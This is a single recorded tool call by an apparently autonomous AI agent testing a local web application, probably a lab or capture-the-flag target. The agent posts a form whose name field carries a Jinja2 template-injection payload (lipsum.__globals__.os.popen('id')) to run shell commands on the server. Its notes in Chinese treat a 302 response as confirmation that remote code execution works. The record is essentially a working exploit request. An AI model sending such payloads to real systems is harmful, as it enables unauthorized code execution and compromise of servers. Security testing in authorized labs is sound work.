# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用lipsum.__globals__.os.popen('id')验证安全RCE原语是否返回302

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 302表示RCE原语可用且无异常，500表示该gadget不可用","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"headers\": \"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ\", \"https\": \"auto\", \"method\": \"POST\", \"post-params\": \"name={% if lipsum.__globals__.os.popen('id').read() %}{{7*7}}{% endif %}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47\", \"redirect-times\": 0, \"show-request\": \"yes\", \"timeout\": 10, \"url\": \"http://127.0.0.1:32789/profile\"}","human_readable_thought":"用lipsum.__globals__.os.popen('id')验证安全RCE原语是否返回302","identifier":"test_safe_read_primitive","next_movements":[]}
```

